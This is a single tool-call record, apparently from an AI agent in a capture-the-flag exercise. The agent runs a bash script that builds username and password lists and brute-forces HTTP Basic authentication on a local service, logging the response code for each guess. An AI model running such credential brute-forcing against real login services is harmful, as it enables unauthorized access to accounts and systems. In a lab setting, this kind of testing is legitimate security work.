# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"T=http://127.0.0.1:32852\nprintf 'admin\\nroot\\nuser\\ntest\\nflag\\nctf\\n' \u003e /tmp/users.txt\nprintf 'admin\\npassword\\n123456\\ntoor\\nroot\\nflag\\nctf\\nctfflag\\nsecret\\npentest\\nletmein\\nwelcome\\nadmin123\\nP@ssw0rd\\n1234\\nqwerty\\n' \u003e /tmp/pw.txt\nprev=''\nwhile read u; do while read p; do\n  b=$(printf '%s:%s' \"$u\" \"$p\" | base64 -w0)\n  code=$(curl -s -o /tmp/r.txt -w '%{http_code}' -H \"Authorization: Basic $b\" $T/)\n  sz=$(wc -c \u003c /tmp/r.txt)\n  echo \"$u:$p -\u003e $code ($sz)\"\ndone \u003c /tmp/pw.txt; done \u003c /tmp/users.txt | sort | uniq -c | sort -rn | head -5","timeout":120},"identifier":"brute_basic_dedup"}
```

